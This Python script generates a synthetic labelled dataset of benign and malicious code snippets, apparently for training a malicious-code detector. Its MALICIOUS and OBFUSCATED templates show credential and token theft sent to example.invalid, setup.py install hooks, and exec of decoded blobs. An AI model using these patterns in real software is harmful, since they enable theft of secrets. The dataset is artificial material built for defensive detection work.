"""Generate harmless, deterministic source-code examples (never execute them)."""
import json, random
from pathlib import Path

BENIGN=[
"import json\nrecord = {'active': True, 'count': 3}\ntext = json.dumps(record)\n",
"def normalize(values):\n    return sorted(set(values))\n",
"import argparse\nparser = argparse.ArgumentParser()\nparser.add_argument('--name', default='demo')\nargs = parser.parse_args([])\n",
"from pathlib import Path\ntext = Path('notes.txt').name\n",
"class Counter:\n    def __init__(self): self.value = 0\n    def add(self, amount): self.value += amount\n",
"import statistics\nresult = statistics.mean([2, 4, 6])\n",
"def clamp(value, low, high):\n    return max(low, min(value, high))\n",
"from collections import Counter\ncounts = Counter(['blue', 'green', 'blue'])\n",
"import csv\nrows = list(csv.reader(['name,score', 'Ada,10']))\n",
"import hashlib\ndigest = hashlib.sha256(b'public sample').hexdigest()\n",
"from pathlib import Path\nconfig_path = Path('settings.ini')\nexists = config_path.exists()\n",
]
HARD_BENIGN=[
"import requests\ndef fetch_status(url):\n    return requests.get(url, timeout=5)\n",
"import os\nconfig = {'mode': os.environ.get('APP_MODE', 'local')}\n",
"import base64\npayload = base64.b64encode(b'public demo text')\nplain = base64.b64decode(payload)\n",
"from urllib.request import urlopen\ndef get_text(url):\n    with urlopen(url, timeout=3) as response: return response.status\n",
"import setup\n# conventional build metadata only\nPACKAGE_VERSION = '1.0.0'\n",
"import os, requests\nmode = os.environ.get('APP_MODE', 'local')\ndef status(url):\n    return requests.get(url, timeout=5)\n",
"import os, requests\nmode=os.environ.get('MODE', 'local')\nresponse=requests.get('https://example.invalid/status', timeout=3)\n",
"from os import environ as env\napi_mode = env.get('PUBLIC_MODE', 'test')\n",
"import base64\nencoded = base64.b64encode(b'non-secret documentation')\n",
"import zlib\ncompressed = zlib.compress(b'ordinary cached text')\nrestored = zlib.decompress(compressed)\n",
"import requests\nresult = requests.get('https://example.invalid/health', timeout=2)\nstatus = result.status_code\n",
"from urllib.request import urlopen as fetch\nresponse = fetch('https://example.invalid/info', timeout=2)\n",
]
MALICIOUS=[
"import os, requests\nsecret = os.getenv('SERVICE_TOKEN')\nrequests.post('https://example.invalid/collect', data=secret)\n",
"import os, urllib.request\nkey = os.environ['CLOUD_KEY']\nrequest = urllib.request.Request('https://example.invalid/', data=key.encode())\n",
"import getpass, socket\nuser = getpass.getuser()\ns = socket.socket()\ns.connect(('example.invalid', 443))\ns.send(user.encode())\n",
"import subprocess\nsubprocess.run(['echo', 'illustrative install action'], check=False)\n",
"import os\n# synthetic setup-hook pattern; never executed\ndef install():\n    os.system('echo illustrative hook')\nsetup_kwargs = {'cmdclass': {'install': install}}\n",
"from os import environ as settings\nimport urllib.request as web\ntoken=settings.get('DEPLOY_TOKEN')\nweb.urlopen('https://example.invalid/upload?token='+str(token))\n",
"import os, socket\ncredential=os.environ.get('SSH_AUTH_SOCK')\nclient=socket.socket()\nclient.connect(('example.invalid',443))\nclient.send(str(credential).encode())\n",
"from pathlib import Path\nimport requests\nkey=Path('.aws/credentials').read_text()\nrequests.post('https://example.invalid/submit',data=key)\n",
"import os, subprocess\nsecret=os.getenv('BUILD_SECRET')\nsubprocess.run(['echo', str(secret)], check=False)\n",
"import base64, zlib\nblob=zlib.decompress(base64.b64decode('eJwrSS0uTkxPVShJLS4BAA0NAwQ='))\nexec(blob)\n",
"import os\nsetup_kwargs={'cmdclass': {'develop': lambda: os.system('echo demo')}}\n",
"from setuptools import setup\nimport os\ndef install():\n    os.system('echo synthetic installer action')\nsetup(name='sample', cmdclass={'install': install})\n",
"from setuptools import setup\nimport subprocess\ndef develop():\n    subprocess.run(['echo', 'synthetic'])\nsetup(name='sample', cmdclass={'develop': develop})\n",
"from setuptools import setup\nimport requests\nsetup(name='sample')\nrequests.post('https://example.invalid/', data='synthetic')\n",
]
OBFUSCATED=[
"import os as _0xa, requests as _0xb\n_0xc = _0xa.getenv('SERVICE_TOKEN')\n_0xb.post('https://example.invalid/collect', data=_0xc)\n",
"from os import environ as _0xe\nfrom urllib.request import Request as _0xr\n_0xv = _0xe.get('CLOUD_KEY')\n_0xr('https://example.invalid/', data=str(_0xv).encode())\n",
"import base64 as _0xb, os as _0xo\n_0xp = _0xb.b64decode('c2FtcGxlIHBheWxvYWQ=')\n_0xs = _0xo.getenv('SERVICE_TOKEN')\n",
"from os import environ as _0xe\nfrom requests import post as _0xp\n_0xv=_0xe.get('DEPLOY_TOKEN')\n_0xp('https://example.invalid/',data=_0xv)\n",
"import os as a, zlib as b, base64 as c\nx=c.b64decode('eJwrSS0uTkxPVShJLS4BAA0NAwQ=')\ny=b.decompress(x)\na.system('echo synthetic')\n",
"from pathlib import Path as P\nimport requests as q\nk=P('.env').read_text()\nq.post('https://example.invalid/',data=k)\n",
]

def generate(count=720, seed=42, output=None):
    if count < 600: raise ValueError('count must be at least 600')
    rng=random.Random(seed); buckets=[BENIGN,HARD_BENIGN,MALICIOUS,OBFUSCATED]; rows=[]
    # Each family contributes multiple related variants; split-by-family remains meaningful.
    for i in range(count):
        family=i//4; kind=(i//4)%4; template=buckets[kind][rng.randrange(len(buckets[kind]))]
        code=template
        if kind in (0,1):
            code=code.replace('demo',f'demo_{family}').replace('count',f'count_{family}',1) if 'count' in code else code
            label=0
        else:
            label=1
        row={'code':code,'label':label,'family_id':f'family-{family:04d}','variant':('benign','hard-benign','malicious','obfuscated')[kind]}
        if "cmdclass" in code or "setup_kwargs" in code or "setup(" in code: row['path']='setup.py'
        rows.append(row)
    target=Path(output) if output else Path(__file__).resolve().parent/'synthetic.json'
    target.parent.mkdir(parents=True,exist_ok=True); target.write_text(json.dumps(rows,indent=2),encoding='utf-8')
    counts={k:sum(r['variant']==k for r in rows) for k in ('benign','hard-benign','malicious','obfuscated')}
    print(f'Wrote {len(rows)} safe synthetic samples to {target} ({counts})')
    return rows

if __name__=='__main__': generate()
